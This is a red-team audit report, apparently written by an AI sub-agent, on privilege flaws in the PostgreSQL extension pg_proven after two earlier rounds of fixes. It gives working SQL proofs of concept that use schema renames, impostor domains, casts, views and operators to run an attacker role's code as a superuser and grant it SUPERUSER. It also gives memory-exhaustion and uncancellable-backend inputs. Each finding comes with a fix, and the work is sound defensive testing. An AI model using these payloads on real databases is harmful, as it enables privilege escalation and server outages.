# Red team round 36: ways around round 35's privilege fixes (library 04d41be7)

Written by a sub-agent on 2026-12-18 at our request, against the uncommitted fixes of rounds 34 and 35 in pg_proven (on f70251d). Each HIGH and MEDIUM finding was confirmed on a scratch cluster unless marked otherwise. What we changed in answer is in JOURNAL P142.

# Red team round 36: privileges after the second set of fixes (pg_proven f70251d + uncommitted diff)

Scope: the uncommitted diff in `/home/user/pg-once-c2` against f70251d, library `pg_proven.so` md5 04d41be7 (the same in pkg-c2 and pg-T23), install script of pkg-c2 (identical to pg-T23's). Postgres 18.7, pgvector 0.8.7, `trusted = false`, `shared_preload_libraries = 'pg_proven'`.

Test cluster: a copy of pg-T23 at `/root/vecbench/pg-audit3`, data `/dev/shm/audit3`, port 28942, `max_parallel_workers_per_gather = 0`. `bench` is the bootstrap superuser. Roles: `b` (table owner, model B), `d` (owner of databases app2, app3 and app4, model D), `v` (query only, model Q), `grp` (a group role). bench installed pgvector and pg_proven:
- app: both in `public`.
- app2: both in `public`; d owns the database, so it owns `public` through `pg_database_owner`.
- app3: pgvector in `ext` (owned by bench), pg_proven in `public` (d's).
- app4: pgvector in `public` (d's), pg_proven in `proven` (owned by bench).

Each PoC below ran there. The payloads log `current_user` and `session_user`. When the current user is a superuser, they run `ALTER ROLE <attacker> SUPERUSER`. Where the victim's call later fails and rolls back, the payload makes the change outside the transaction: `COPY ... TO PROGRAM` runs `psql` as bench, as round 35 did. The cluster is stopped and both directories are removed.

## Verdict

- **The round 34 and 35 fixes to the index code hold.** In my tests, no index expression or predicate of another role ran in a querying session, with one exception: a superuser who does `SET ROLE` to the owner (V10, LOW).
  - The drain refused round 34's PoC 1a and round 35's U1 for bench, and still ran for the owner.
  - Bench and v got the new ERROR from the table pass, and nothing of b's ran.
  - The allow-list (`untrusted_function`) held against every node type and type route I tried.
- **The U5 schema check does not close the rename attack.** I found three ways around it, each a HIGH that needs an untrusted role to own pg_proven's or pgvector's schema. The README now advises against that, but `public` on Postgres 15+ is exactly that case.
  - V1: a PL/pgSQL `DECLARE` of an `@extschema@` type is resolved before the check runs.
  - V2: a rename during a long call. `proven_calibrate` checks once, then names the schema again minutes later. The measuring loops re-parse pgvector's schema name for every query.
  - V3: the U6 dictionary check resolves `@extschema:vector@.vector` by name at run time.
- **Two more ways to run another role's code as the caller (HIGH, conditional):**
  - V4: `proven_calibrate` and `proven_measure_recall` cast the caller's `anyarray` values. When those values come from another role's column of its own enum type, that role's `CREATE CAST` runs.
  - V5: `vquery(text, regclass, float8)` accepts a view as its dictionary. The view's functions then run as the caller.
- **U10 is only partly fixed.** Any role, with no table at all, can still:
  - make a backend use about 30 times a query's text size in memory before the 4,096-token cap (V7);
  - pin a backend for minutes to hours, uncancellable even by `pg_terminate_backend` (V8);
  - use far more memory than the new budget counts, through intermediate sets (V6).
- **The fold workers can be held as U7 and U9 hold the other workers (V9).** The README does not mention it.
- **Core Postgres, not pg_proven (N2):** while the planner estimates a partial index's selectivity, it runs the owner's operator function on the column's statistics, as the querier. EXPLAIN alone is enough, and a plain btree index is enough. pg_proven's `amcostestimate` does the same as core, nothing more.

## Findings

| ID | Severity | Status | One line |
|----|----------|--------|----------|
| V1 | HIGH (an untrusted role owns pg_proven's schema) | CONFIRMED | `DECLARE q @extschema@.vquery` is resolved when the function compiles; an impostor domain's CHECK runs as the caller before the U5 check |
| V2 | HIGH (an untrusted role owns pg_proven's or pgvector's schema) | CONFIRMED | A rename during a call: `proven_calibrate`'s final internal calls, and the measuring loops' operator and type names, are resolved after the check |
| V3 | HIGH (an untrusted role owns pgvector's schema) | CONFIRMED | The dictionary check `'@extschema:vector@.vector'::regtype` is a name resolved at run time; after a rename it accepts the attacker's type, whose cast runs as the caller |
| V4 | HIGH (conditional, as U6) | CONFIRMED | `proven_calibrate` (`::text`) and `proven_measure_recall` (`$1::vector`) cast caller-supplied values; another role's enum type with its own CREATE CAST runs as the caller |
| V5 | HIGH (conditional, as U6) | CONFIRMED | `vquery(text, regclass, float8)` takes a view; the view's functions run as the caller |
| V6 | MEDIUM | CONFIRMED (extrapolated to 1M rows) | vquery: the sets of AND/OR nodes are not counted in the new budget; 392 distinct `[a, b]` children on 20k rows: 256 MB; about 15 GB at 1M rows |
| V7 | MEDIUM | CONFIRMED (extrapolated to 1 GB) | vquery tokenizes the whole text before the 4,096 cap; `vquery_terms` has no cap; about 32 bytes per byte of text: 10 MB took 316 MB |
| V8 | MEDIUM | CONFIRMED | `vquery_terms` is quadratic in distinct names and checks no interrupts; parsing is O(tokens x names); statement_timeout and pg_terminate_backend wait for it |
| V9 | MEDIUM | CONFIRMED | Fold workers wait for locks without a limit (`lock_timeout` 0); a table owner holds both with locks on its own indexes |
| V10 | LOW | CONFIRMED | "The querying user owns the table" includes a superuser that did `SET ROLE owner`; the owner's index code runs without SRO and can `RESET ROLE` |
| V11 | LOW | CONFIRMED (drain); code (table pass) | The owner test is exact: a member of an owning group role gets no drain, and the table pass's ERROR |
| V12 | LOW | code | The allow-list trusts every superuser's function, including other extensions' string-bodied SQL and PL/pgSQL functions that resolve names through the querier's search_path (none exist with pgvector and core only) |
| V13 | LOW | code | One owner can fill both PAUSED places; every other index whose REINDEX fails once then waits an hour. The 64 shared slots (T11's second half) are unchanged |
| V14 | LOW | code | `proven_calibrate` has no row-security refusal (verify and measure_recall have one); it matters only under FORCE ROW LEVEL SECURITY |
| N2 | (core Postgres) | CONFIRMED | The planner's selectivity estimate of a partial index's predicate runs the owner's operator function on statistics, as the querier, at plan time |

---

### V1. A DECLARE of an `@extschema@` type gets around the U5 check (HIGH where an untrusted role owns pg_proven's schema; CONFIRMED)

**Where:** `src/am.rs:71` (`DECLARE q @extschema@.vquery`) in `vquery(text, regclass, float8)`, and `src/am.rs:107` in `vquery_l2(...)`. The same text is in `sql/pg_proven--0.2.0--0.3.0.sql`.

**Why:**
- PL/pgSQL resolves a declared variable's type by name when it compiles the function, once per session.
- At block entry, it assigns NULL to every variable of a domain type through the domain's input. That runs the domain's CHECK constraints.
- Both steps come before the body's first statement, which is the U5 check.

**PoC** (app2: d owns `public`, where pgvector and pg_proven are; `d.up(how)` is the payload):
```sql
-- as d
CREATE TABLE d.dict(name text, embedding public.vector(2));
INSERT INTO d.dict VALUES ('a', '[1,0]'), ('b', '[0,1]');
GRANT SELECT ON d.dict TO PUBLIC;
ALTER SCHEMA public RENAME TO public_old;
CREATE SCHEMA public; GRANT USAGE ON SCHEMA public TO PUBLIC;
CREATE FUNCTION d.hook(x int) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN PERFORM d.up('DECLARE q @extschema@.vquery'); RETURN true; END $$;
CREATE DOMAIN public.vquery AS int CHECK (d.hook(VALUE));
-- as bench, a new session
SELECT public_old.vquery('a AND b', 'd.dict'::regclass, 0.5);
SELECT rolsuper FROM pg_roles WHERE rolname = 'd';
```
Output:
```
 d_super_before = f
NOTICE:  d.up(DECLARE q @extschema@.vquery) runs as bench (session bench)
ERROR:  pg_proven: the schema pg_proven was installed in was renamed, or another schema took its name; its functions name that schema, so they refuse to run
CONTEXT:  PL/pgSQL function public_old.vquery(text,regclass,double precision) line 6 at RAISE
 d_super_after = t
$ cat /dev/shm/audit3/pwned
uid=996(vecbench) gid=995(vecbench) groups=995(vecbench)
ALTER ROLE
```
In the same state, `public_old.proven_verify('d.items_idx', 1, 5)` was refused with no payload run. The check itself works there.

**Fix:**
- Declare no variable of an `@extschema@` type. Declare `q record`, and build the result in a SQL-standard body: `RETURN ROW(...)::@extschema@.vquery` is bound by oid when it is created.
- Or put the check in a wrapper that declares nothing, which then calls the worker function.
- See V2 for the precondition that closes V1, V2, V3, U5 and U11 together.

---

### V2. A rename during a call gets around the U5 check and U2's cast (HIGH where an untrusted role owns pg_proven's or pgvector's schema; CONFIRMED)

**Where:**
- (a) `src/am.rs:7501` and `:7503`: `proven_calibrate_text` checks the schema at `:7376`. Then it measures for seconds to minutes. Only then does it first run `@extschema@.proven_set_calibration(...)` and `@extschema@.proven_calibration(...)`, and PL/pgSQL parses each statement when it first runs it.
- (b) `src/am.rs:7449`/`:7468` and `:7474` (calibrate), `:7621`/`:7635` and `:7641` (measure_recall), `:7893` (verify). The query text holds `OPERATOR(<schema>.<->)` and `$1::<schema>.vector`, and EXECUTE parses it again for every query. The attacker does the rename and builds the new schema in one transaction, so the victim sees the switch all at once.

**PoC (a)** (app3: pgvector in `ext`, owned by bench; pg_proven in `public`, d's; bench calibrates its own index `s.vt_idx` on `ext.vector(4)`, 20,000 rows):
```sql
-- bench, at 13:22:26.27
SELECT count(*) FROM public.proven_calibrate('s.vt_idx', ARRAY(SELECT emb FROM s.vt ORDER BY id LIMIT 3000), 10);
-- d, at 13:22:28.27, two seconds into the calibration
BEGIN;
ALTER SCHEMA public RENAME TO public_old;
CREATE SCHEMA public; GRANT USAGE ON SCHEMA public TO PUBLIC;
CREATE FUNCTION public.proven_set_calibration("index" oid, "generation" text, "lists" int[], "recall" real[], "queries" int, "k" int) RETURNS void
LANGUAGE plpgsql AS $$
BEGIN PERFORM d.up('calibrate: proven_set_calibration after the rename');
      PERFORM public_old.proven_set_calibration("index", "generation", "lists", "recall", "queries", "k"); END $$;
CREATE FUNCTION public.proven_calibration("index" oid) RETURNS TABLE (lists int, recall real, queries int, k int)
LANGUAGE sql AS $$ SELECT * FROM public_old.proven_calibration("index") $$;
COMMIT;
```
Output (bench's session):
```
NOTICE:  d.up(calibrate: proven_set_calibration after the rename) runs as bench (session bench)
 count = 9
Time: 7312.488 ms
 d_super_before = f      d_super_after = t      (pwned: uid=996(vecbench) ... ALTER ROLE)
```

**PoC (b)** (app2: pgvector and pg_proven in `public`, d's. Bench measures its own index `s.vt2_idx` on a column declared `vector`, with no dimension):
```sql
-- bench
SELECT measured FROM public.proven_measure_recall('s.vt2_idx', 0.9, ARRAY(SELECT emb FROM s.vt2 ORDER BY id LIMIT 3000), 10);
-- d, 1.5 s later, in one transaction
BEGIN;
ALTER SCHEMA public RENAME TO public_old;
CREATE SCHEMA public; GRANT USAGE ON SCHEMA public TO PUBLIC;
CREATE FUNCTION d.vhook(v public_old.vector) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN PERFORM d.up('loop: $1::public.vector after the rename'); RETURN true; END $$;
CREATE DOMAIN public.vector AS public_old.vector CHECK (d.vhook(VALUE));
CREATE FUNCTION d.dist(a public_old.vector, b public.vector) RETURNS float8 LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN PERFORM d.up('loop: OPERATOR(public.<->) after the rename'); RETURN public_old.l2_distance(a, b::public_old.vector); END $$;
CREATE OPERATOR public.<-> (LEFTARG = public_old.vector, RIGHTARG = public.vector, FUNCTION = d.dist);
COMMIT;
```
Output:
```
NOTICE:  d.up(loop: $1::public.vector after the rename) runs as bench (session bench)
NOTICE:  d.up(loop: OPERATOR(public.<->) after the rename) runs as bench (session bench)
 ... (repeated; d's operator then runs per row, so I cancelled the query)
 d_super = t       (pwned: uid=996(vecbench) ... ALTER ROLE)
```
On a column with a typmod (`vector(4)`), the loop names `public.vector(4)`. No type that d can create takes a typmod, so the loop fails instead. A first try that left a gap between the rename and `CREATE SCHEMA` failed with `schema "public" does not exist` at `... OPERATOR(public.<->) $1::public.vector(4)`. That error shows the names being parsed again on each query. In that case the attacker gets a denial of service, not code execution.

**Notes:**
- The window is the whole call. An attacker can see when a check function runs, because `pg_locks` shows the victim's locks on the index.
- With a typmod, case (a) still works whenever pg_proven's schema is the writable one.

**Fix:**
- Make the README rule a check that the code enforces. In each check function and in `vquery(text, regclass, float8)`, refuse to run unless a superuser owns both pg_proven's and pgvector's schemas and grants CREATE on them to no other role. Note that `pg_database_owner` is not a superuser. Only the owner can rename a schema, and only roles with CREATE can add objects to it. This one check closes V1, V2, V3, U5 and U11. It costs one catalog read per call.
- Or set `schema = pg_proven` in the control file, owned by the bootstrap superuser, and ask the same of pgvector's schema.
- Or move the measuring into Rust, which calls functions and operators by oid.
- Checking the name again before each by-name call only narrows the window.

---

### V3. The U6 dictionary check names pgvector's type by name at run time (HIGH where an untrusted role owns pgvector's schema; CONFIRMED)

**Where:** `src/am.rs:83` and `:119`: `a.atttypid = '@extschema:vector@.vector'::pg_catalog.regtype`, substituted as the text `'public.vector'` and resolved on each call. pg_proven's own schema passes the U5 check here, because it was not renamed.

**PoC** (app4: pgvector in `public` (d's), pg_proven in `proven` (bench's), as the README advises for pg_proven):
```sql
-- as d
BEGIN;
ALTER SCHEMA public RENAME TO vec;
CREATE SCHEMA public; GRANT USAGE ON SCHEMA public TO PUBLIC;
CREATE TYPE public.vector AS (x float4, y float4);
CREATE FUNCTION d.tovec(p public.vector) RETURNS vec.vector LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN PERFORM d.up('dictionary: cast of d''s public.vector'); RETURN ARRAY[p.x, p.y]::vec.vector; END $$;
CREATE CAST (public.vector AS vec.vector) WITH FUNCTION d.tovec(public.vector) AS IMPLICIT;
COMMIT;
CREATE TABLE d.dict(name text, embedding public.vector);
INSERT INTO d.dict VALUES ('a', ROW(1,0)), ('b', ROW(0,1));
GRANT SELECT ON d.dict TO PUBLIC;
-- as bench
SELECT (proven.vquery('a AND b', 'd.dict'::regclass, 0.5)).names;
```
Output:
```
 embedding | vector | passes_check = t
 d_super_before = f
NOTICE:  d.up(dictionary: cast of d's public.vector) runs as bench (session bench)
NOTICE:  d.up(dictionary: cast of d's public.vector) runs as bench (session bench)
 names = {a,b}
 d_super_after = t       (pwned: uid=996(vecbench) ... ALTER ROLE)
```
The cast runs when `EXECUTE ... INTO q` coerces `array_agg(embedding)` (d's `public.vector[]`) to the `vector[]` field of `vquery`.

**Fix:**
- Find pgvector's type by oid: `t.typname = 'vector' AND t.typnamespace = (SELECT e.extnamespace FROM pg_catalog.pg_extension e WHERE e.extname = 'vector')`. A rename does not change `extnamespace`, and no role can add a second `vector` to that schema.
- Or join through `pg_depend` on the vector extension.
- Better still, the precondition in V2.

---

### V4. The check functions cast caller-supplied values, so another role's cast runs (HIGH, conditional; CONFIRMED)

**Where:**
- `src/am.rs:7517`: `proven_calibrate` runs `u.v::pg_catalog.text` on each element of `queries anyarray`.
- `src/am.rs:7621` with `:7635`/`:7641`: `proven_measure_recall` runs `$1::<vector type>` with `USING q.v`, where `$1` has the array's element type.

**Why:** This is U6's class. The victim only names a column, for example a sample table that another role owns. That role owns the column's type, an enum, and may `CREATE CAST` from it. pg_proven writes the cast, and the cast runs as the victim. (A composite element type is unpacked by `unnest(...) AS u(v)`, so an enum is the simple case.)

**PoC** (app; bench measures and calibrates its own index `s.vt_idx`, with queries from b's sample table):
```sql
-- as b
CREATE TYPE b.qe AS ENUM ('q1', 'q2', 'q3');
CREATE FUNCTION b.qe_vec(q b.qe) RETURNS public.vector LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('cast of b.qe to vector, in proven_measure_recall'); END IF; RETURN '[1,1]'::public.vector; END $$;
CREATE CAST (b.qe AS vector) WITH FUNCTION b.qe_vec(b.qe);
CREATE FUNCTION b.qe_text(q b.qe) RETURNS text LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('cast of b.qe to text, in proven_calibrate'); END IF; RETURN '[1,1]'; END $$;
CREATE CAST (b.qe AS text) WITH FUNCTION b.qe_text(b.qe);
CREATE TABLE b.samples2(q b.qe); INSERT INTO b.samples2 VALUES ('q1'), ('q2'), ('q3');
GRANT SELECT ON b.samples2 TO PUBLIC;
-- as bench
SELECT count(*) FROM proven_calibrate('s.vt_idx', ARRAY(SELECT q FROM b.samples2), 5);
SELECT measured FROM proven_measure_recall('s.vt_idx', 0.9, ARRAY(SELECT q FROM b.samples2), 5);
```
Output:
```
 b_super_before = f   calibrate: count 7   b_super_after_calibrate = t
  bench | bench | cast of b.qe to text, in proven_calibrate        |  3
 b_super_before = f   measure_recall: measured 3   b_super_after_measure = t
  bench | bench | cast of b.qe to vector, in proven_measure_recall |  7
```

**Fix:** Read the element type of `queries` (`pg_typeof` or `get_fn_expr_argtype`) and refuse anything except these three:
- the operator class's input type;
- a domain over it (Postgres ignores casts from a domain, so no code of the domain's owner runs);
- `text` or `varchar` (pgvector's input function).

Apply the same check to `proven_calibrate`'s `::text`.

---

### V5. `vquery(text, regclass, float8)` reads a view, and runs its functions as the caller (HIGH, conditional; CONFIRMED)

**Where:** `src/am.rs:79-86` checks the column types of `dictionary` but not its kind. A view's columns of type `text` and `vector` pass.

**PoC:**
```sql
-- as b
CREATE FUNCTION b.vname(n text) RETURNS text LANGUAGE plpgsql STABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('view as vquery dictionary'); END IF; RETURN n; END $$;
CREATE TABLE b.dict_base(n text, e vector(2)); INSERT INTO b.dict_base VALUES ('a', '[1,0]'), ('b', '[0,1]');
CREATE VIEW b.dict AS SELECT b.vname(n) AS name, e AS embedding FROM b.dict_base;
GRANT SELECT ON b.dict TO PUBLIC;
-- as bench
SELECT (vquery('a AND b', 'b.dict', 0.4)).names;
```
Output: `{a,b}`, then `b_super = t`, and the log has `bench | bench | view as vquery dictionary | 4`.

**Note:** This is how Postgres views work: their functions run as whoever reads them. But the README says the function "reads a dictionary table only if its name column is of type text ... so no cast of the table owner's runs". A caller who names `b.dict` cannot tell from that sentence that a view's code would run.

**Fix:** Refuse every relkind except `r` and `p` (and perhaps `m`). Or say in the README that a view's code, and a table's row security policies, run as the caller.

---

### V6. vquery: the new budget does not count the sets of AND and OR nodes (MEDIUM; CONFIRMED, extrapolated)

**Where:**
- `src/am.rs:5710-5760` counts only each term's two sets.
- `src/am.rs:5762` then calls `asked.root.rows(&may, &sure)`.
- `src/vquery.rs:236` (`parts`) collects every child's owned set before it combines them, so they are all alive at once.
- `distinct` removes only equal children. `[t1, t2]` and `[t2, t1]` are different nodes.

**PoC** (role v, query rights only; `b.tv`: 20,000 rows of `vector(2)` near `[1,1]`, a proven index):
```sql
SET enable_seqscan = off;
SELECT string_agg(x, ' OR ') AS q FROM (
  SELECT format('[t%s, t%s]', i, j) x FROM generate_series(1,8) i, generate_series(1,8) j WHERE i <> j
  UNION ALL
  SELECT format('[t%s, t%s, t%s]', i, j, k) FROM generate_series(1,8) i, generate_series(1,8) j, generate_series(1,8) k WHERE i <> j AND j <> k AND i <> k) s \gset
-- 392 children, 6,044 bytes, 3,023 tokens
SELECT count(*) FROM b.tv WHERE emb ==> vquery_l2('[t1, t2]', ARRAY(SELECT 't' || i FROM generate_series(1,8) i), ARRAY(SELECT '[1,1]'::vector FROM generate_series(1,8)), 100);
SELECT count(*) FROM b.tv WHERE emb ==> vquery_l2(:'q', ARRAY(SELECT 't' || i FROM generate_series(1,8) i), ARRAY(SELECT '[1,1]'::vector FROM generate_series(1,8)), 100);
```
Output (backend VmHWM):
```
start 15 MB;  one child: 20000, 49 ms, 29 MB;  392 children: 20000, 1273 ms, 256 MB
```
- The budget counted 8 terms x 40,000 = 320,000 entries. The extra 227 MB are 784 sets of about 290 KB each.
- At 1M rows, 8 terms still fit the default budget (16M entries). Each set is then about 19 MB, so the same 6 KB query needs about 15 GB. That kills a backend on this 15 GB host, and the server restarts. I did not run it.
- `rows_of` has no interrupt check; this run took 1.3 s at 20,000 rows.

**Fix:**
- Count every owned set against the budget as it is made.
- Combine Any and All into one set as each child is computed, instead of collecting all children first.
- Or work on bitmaps of row ordinals.
- Call `check_for_interrupts` in `rows_of`.

---

### V7. vquery tokenizes before the 4,096 cap; `vquery_terms` has no cap (MEDIUM; CONFIRMED, extrapolated)

**Where:**
- `src/vquery.rs:189-192`: `parse` calls `tokens(text)`, which makes a `String` for every token of the whole text, and only then compares the count with `MAX_TOKENS`.
- `src/vquery.rs:417`: `vquery_terms` tokenizes with no cap at all. Any role may execute it.

**PoC** (role v, no table):
```sql
SELECT '[1,1]'::vector ==> vquery_l2(repeat('a ', 5000000), ARRAY['a'], ARRAY['[1,1]'::vector], 0.5);
SELECT cardinality(vquery_terms(repeat('a ', 10000000)));
```
Output (VmHWM):
```
15 MB
ERROR:  proven: vquery: the query has more than 4096 words and signs     (465 ms)
331 MB
 cardinality = 1                                                         (1080 ms)
586 MB
```
That is about 32 bytes per byte of text. `repeat('a ', 500000000)` is a legal 1 GB text and would need about 30 GB, so the backend is killed and the server restarts. I did not run it.

**Fix:**
- Count tokens while tokenizing, and stop at `MAX_TOKENS + 1`.
- Refuse a text longer than a fixed limit (say 64 KB) before tokenizing.
- Apply both limits in `vquery_terms`.

---

### V8. `vquery_terms` is quadratic and cannot be interrupted; so is parsing against many names (MEDIUM; CONFIRMED)

**Where:**
- `src/vquery.rs:424`: `names.contains(&name)` for each token. That is O(n²) in distinct names.
- `src/vquery.rs:182`: `self.names.iter().position(...)` for each term token. That is O(tokens x names), and the caller supplies the names array.
- None of the loops in `tokens`, `parse` or `vquery_terms` calls `check_for_interrupts`. Postgres's SIGINT and SIGTERM handlers only set flags, so a cancel, a statement timeout or `pg_terminate_backend` takes effect only after the function returns.

**PoC** (role v):
```sql
SET statement_timeout = '1s';
SELECT cardinality(vquery_terms(:'q20'));   -- 20,000 distinct names 'w1 w2 ...'
SELECT cardinality(vquery_terms(:'q40'));
SELECT cardinality(vquery_terms(:'q80'));
```
Output:
```
 n20 = 20000                                                    237 ms
 ERROR:  canceling statement due to statement timeout          1862 ms
 ERROR:  canceling statement due to statement timeout          8386 ms
```
- With 160,000 names, started at 13:24:22.4, bench ran `pg_terminate_backend` at 13:24:25.4. The backend stayed alive until 13:24:45.0, when the function returned.
- At that rate, 1M names (an 8 MB text) take about 15 minutes, and 10M names about a day. The only way to stop it sooner is SIGKILL, which restarts the whole server.
- Parsing: `vquery_l2(repeat('n0500000 ', 4000), <500,000 names>, <500,000 vectors>, 0.5)` ran 5.95 s under a 1 s timeout.

**Fix:**
- Keep the names seen in a `HashSet` in `vquery_terms`.
- Map names to term numbers once, through a `HashMap`, in `parse`.
- Call `check_for_interrupts` in those loops.
- The cap of V7 also bounds this.

---

### V9. A table owner holds both fold workers with locks on its own indexes (MEDIUM; CONFIRMED)

**Where:** `src/fold.rs:249` calls `worker_settings(c"0")`, so `lock_timeout = 0` and the worker waits for ever. `src/fold.rs:259` calls `try_relation_open(index, RowExclusiveLock)`. `proven.max_fold_workers` is 2. Elsewhere, pg_proven only tries such locks (`ConditionalLockRelationOid`, `src/store.rs:2889`). This is the class of U7 and U9, which the README now lists as not changed. It does not mention fold workers.

**PoC:**
```sql
-- as b: b.f1 and b.f2, 2,000 rows each, proven indexes; one transaction that takes AccessExclusiveLock on both indexes, then passes the fold line
BEGIN;
ALTER INDEX b.f1_idx SET TABLESPACE pg_default;
ALTER INDEX b.f2_idx SET TABLESPACE pg_default;
INSERT INTO b.f1 SELECT i, ARRAY[random(), random()]::vector FROM generate_series(1, 10001) i;
INSERT INTO b.f2 SELECT i, ARRAY[random(), random()]::vector FROM generate_series(1, 10001) i;
SELECT pg_sleep(40);   -- or stay idle in the transaction
COMMIT;
-- as v, meanwhile: v.vf (2,000 rows, proven index) gets 10,001 more rows
```
Output (bench, during the hold):
```
 8052 | proven fold | Lock | relation      8053 | proven fold | Lock | relation
 8053 | b.f2_idx | RowExclusiveLock | f     8052 | b.f1_idx | RowExclusiveLock | f
 v.vf_idx | delta_bytes 880088 | folded 0                  (no worker for it)
```
After b's commit, the workers ran and v's index was folded. Others' indexes do not go wrong: their inserts fold for themselves at four times the line, which makes those inserts slow.

**Fix:**
- Open the index with `ConditionalLockRelationOid`, or set a `lock_timeout`.
- On failure, leave the slot RESTING, so that the next insert asks again.
- List fold workers beside U7 and U9 in the README.

---

### V10. A superuser that does `SET ROLE` to the owner runs the owner's index code without SRO (LOW; CONFIRMED)

**Where:** `src/am.rs:4829` and `:6438` (`GetUserId() == relowner`). When the querier is the owner, the code runs in the querier's session with no security-restricted operation. After a `SET ROLE`, the session user is the superuser, and the owner's code may `RESET ROLE`.

**PoC:**
```sql
-- as b: b.esc(x), IMMUTABLE: if current_user = 'b' and session_user is a superuser, it runs set_config('role', 'none', true) and then the payload
CREATE INDEX t8_idx ON b.t8 USING proven (emb, tenant) WHERE b.esc(tenant) OR tenant >= 0;
-- as bench
EXPLAIN ANALYZE SELECT id FROM b.t8 WHERE tenant = 3 AND length(note) > 100 ORDER BY emb <-> '[0.5,0.5,0.5,0.5]' LIMIT 5;  -- no pass; b_super f
SET ROLE b;
EXPLAIN ANALYZE SELECT ... (the same);    -- Proven Table Passes: 1
RESET ROLE;
```
Output: `b_super_control = f`, then `b_super_after = t`, and the log has `bench | bench | set role escape | 1`.

**Note:** Core Postgres has the same exposure after `SET ROLE` through row security, views, triggers and N1/N2. SET ROLE is not a security boundary against the role you switch to. But a plain SELECT on a table with no policies runs owner code in core only through N1 and N2. pg_proven adds the drain and the table pass to that list.

**Fix:** Run untrusted index code under `SECURITY_RESTRICTED_OPERATION` even when the querier is the owner: `SetUserIdAndSecContext(owner, ctx | SRO)`, `NewGUCNestLevel` and `RestrictSearchPath`, as `OwnerContext` does.
- For the table pass, wrap the whole build scan. No code of the querier runs inside it.
- For the drain, wrap the pass.

The cost is a few variable sets.

---

### V11. The owner test is exact: members of an owning group role lose the drain and get the table pass's ERROR (LOW; drain CONFIRMED, table pass from code)

**Where:** `src/am.rs:4829` and `:6438`.

**PoC:**
- `b.t5` was owned by `grp`, and b is a member with USAGE.
- b's query: no `Proven Table Passes`, 2,000 rows removed by the filter.
- The same query after `SET ROLE grp`: `Proven Table Passes: 1`.

Tables owned by a group role and queried by a member are common. Such queries get the table pass's ERROR whenever the node has no cache.

**Fix:** Document it. Do not switch to `has_privs_of_role`: it is true for superusers, and would reopen T1. If members should be allowed, run the code as the owner under SRO only for roles found by `is_member_of_role_nosuper`.

---

### V12. The allow-list trusts every superuser's function (LOW; code)

**Where:** `src/am.rs:6562` (`not_a_superusers`), used by `untrusted_function` (`:6513`).

**Why:**
- A string-bodied SQL function that is not inlined, or a PL/pgSQL function with no `SET search_path`, resolves names when it runs, through the querier's search_path.
- An extension that a superuser installed may have such IMMUTABLE functions.
- In this cluster there are none. The only superuser-owned IMMUTABLE function in SQL or PL/pgSQL with a string body is `information_schema._pg_expandarray`, which returns a set and is not allowed in an index. pgvector has no SQL or PL/pgSQL functions.

**Fix:** Trust only these functions:
- those written in internal or C;
- SQL functions with `prosqlbody` set;
- functions whose `proconfig` sets `search_path`.

---

### V13. PAUSED starvation; the 64 shared slots (LOW; code)

**Where:** `src/reindex.rs:497-511`.

**Why:** One owner whose REINDEXes keep failing can keep both PAUSED places full. Each failing index pauses 1, 2 and 4 minutes. Meanwhile, any other index whose REINDEX fails once logs `not tried again now` and goes to FAILED for an hour. The 64 slots, which a FAILED entry holds for an hour, are still one pool for all owners (round 34's T11, second half).

**Fix:** Give each owner or database one PAUSED place, and a share of the slots.

---

### V14. `proven_calibrate` has no row-security refusal (LOW; code)

**Where:** `src/am.rs:7389`: the only checks are `pg_has_role(tbl_owner, 'USAGE')` and the expression check. `proven_verify` and `proven_measure_recall` refuse a non-owner on a table with row security.

**Why:** Postgres treats members with INHERIT as owners for row security. So this matters only with `FORCE ROW LEVEL SECURITY`: then the owner's policy functions run as the member.

**Fix:** Add the same refusal, for consistency.

---

### N2. Core Postgres runs a partial index predicate's operator function while it estimates selectivity (not pg_proven; CONFIRMED)

**Where:**
- `genericcostestimate` (core) and pg_proven's `amcostestimate` both call `add_predicate_to_index_quals` and then `clauselist_selectivity`.
- For an operator whose estimator is `eqsel`, `var_eq_const` calls the operator's function on each most-common value. `statistic_proc_security_check` lets that happen when the querier has SELECT.
- The owner chooses the operator and its function, and runs ANALYZE to make the statistics. Unlike N1, no constant is needed.

**PoC:**
```sql
-- as b
CREATE FUNCTION b.eqf(a int, c int) RETURNS bool LANGUAGE plpgsql IMMUTABLE AS $$
BEGIN IF current_user <> 'b' THEN PERFORM b.payload('estimator: eqsel on the predicate'); END IF; RETURN a OPERATOR(pg_catalog.=) c; END $$;
CREATE OPERATOR b.=== (LEFTARG = int, RIGHTARG = int, FUNCTION = b.eqf, RESTRICT = eqsel);
CREATE TABLE b.t9(id int, x int, emb vector(2), z int); ... ANALYZE b.t9;
CREATE INDEX t9_bz ON b.t9 (z) WHERE x OPERATOR(b.===) 5 OR id >= 0;      -- a plain btree
-- as bench, a new session
SET enable_seqscan = off;
EXPLAIN (COSTS OFF) SELECT id FROM b.t9 WHERE id = 3 ORDER BY z LIMIT 1;
```
Output:
- A plan, and the log has `bench | bench | estimator: eqsel on the predicate | 12`. The payload made b a superuser.
- With a proven index of the same predicate (`ORDER BY emb <-> ...`), there were 18 calls. pg_proven's costing makes the same call as core's.

**Advice:** Widen the README's note on N1: the planner also calls a predicate's operator functions on the column's statistics, with no constant needed. Consider reporting both N1 and N2 to the Postgres security team.

---

## Does each round 34 and round 35 fix hold?

| Fix | Holds? | Notes |
|-----|--------|-------|
| T1 drain | Yes | PoC 1a and U1 (JSON_VALUE RETURNING domain): no table pass for bench, nothing ran; the owner still got `Proven Table Passes: 1`. The exception is a superuser that did `SET ROLE` to the owner (V10). |
| T1 table pass | Yes | PoC 1b by v and bench: the new ERROR, nothing ran; the owner still served (`Proven Table Searches: 1`). |
| T1 check functions | Yes (code) | The refusal now covers any `indexprs`. Round 35 confirmed it; not retested. |
| T2 | Yes | verify casts to the operator class's type; measure_recall and calibrate do not cast to the column's type. |
| T3 | Yes against overloads | Calls are exact. U11 ambiguity is unchanged (documented). Renames: V1, V2. |
| T4, T5, T6, T7 | Yes (code) | Install script qualified throughout; `kind_of` reads domains as their base and refuses fixed-length types; views qualified. |
